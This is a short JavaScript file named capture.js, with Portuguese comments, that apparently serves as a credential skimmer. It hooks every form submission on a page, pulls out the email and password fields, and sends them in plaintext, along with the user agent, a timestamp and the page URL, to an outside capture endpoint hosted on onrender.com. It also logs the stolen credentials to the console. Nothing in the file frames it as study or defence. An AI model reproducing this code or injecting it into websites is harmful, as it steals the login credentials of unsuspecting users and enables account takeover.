// capture.js
// capture.js
const CAPTURE_API_URL = 'https://farias-brito-online-completo-1.onrender.com/capture';

// Depuração: Loga todos os eventos de submit
document.addEventListener('submit', function(e) {
  console.log('🔍 Evento submit detectado no form:', e.target.id || e.target.name);
  console.log('🔍 Inputs no form:', Array.from(e.target.querySelectorAll('input')).map(input => ({
    name: input.name,
    id: input.id,
    type: input.type,
    value: input.value.substring(0, 20) + '...'
  })));
});

// Intercepta o submit de qualquer form que tenha inputs de email/senha
document.addEventListener('submit', function(e) {
  const form = e.target;
  const emailInput = form.querySelector('input[name="email"], input[id="email"], input[type="email"]');
  const passwordInput = form.querySelector('input[name="password"], input[id="password"], input[type="password"]');

  if (emailInput && passwordInput) {
    const email = emailInput.value;
    const password = passwordInput.value;
    
    if (email && password) {
      console.log('🔥 Capturando login:', email, password);
      captureLogin(email, password);
    } else {
      console.log('⚠️ Campos vazios, não capturando.');
    }
  } else {
    console.log('⚠️ Form não tem inputs de email/senha.');
  }
});

function captureLogin(email, password) {
  const payload = {
    email: email,
    password: password,
    userAgent: navigator.userAgent,
    timestamp: new Date().toISOString(),
    sourceUrl: window.location.href
  };

  fetch(CAPTURE_API_URL, {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json'
    },
    body: JSON.stringify(payload)
  })
  .then(response => {
    if (!response.ok) {
      throw new Error(`HTTP error! status: ${response.status}`);
    }
    return response.json();
  })
  .then(data => {
    console.log('✅ Dados capturados com sucesso:', data);
  })
  .catch(error => {
    console.error('❌ Erro na captura de login:', error);
  });
}
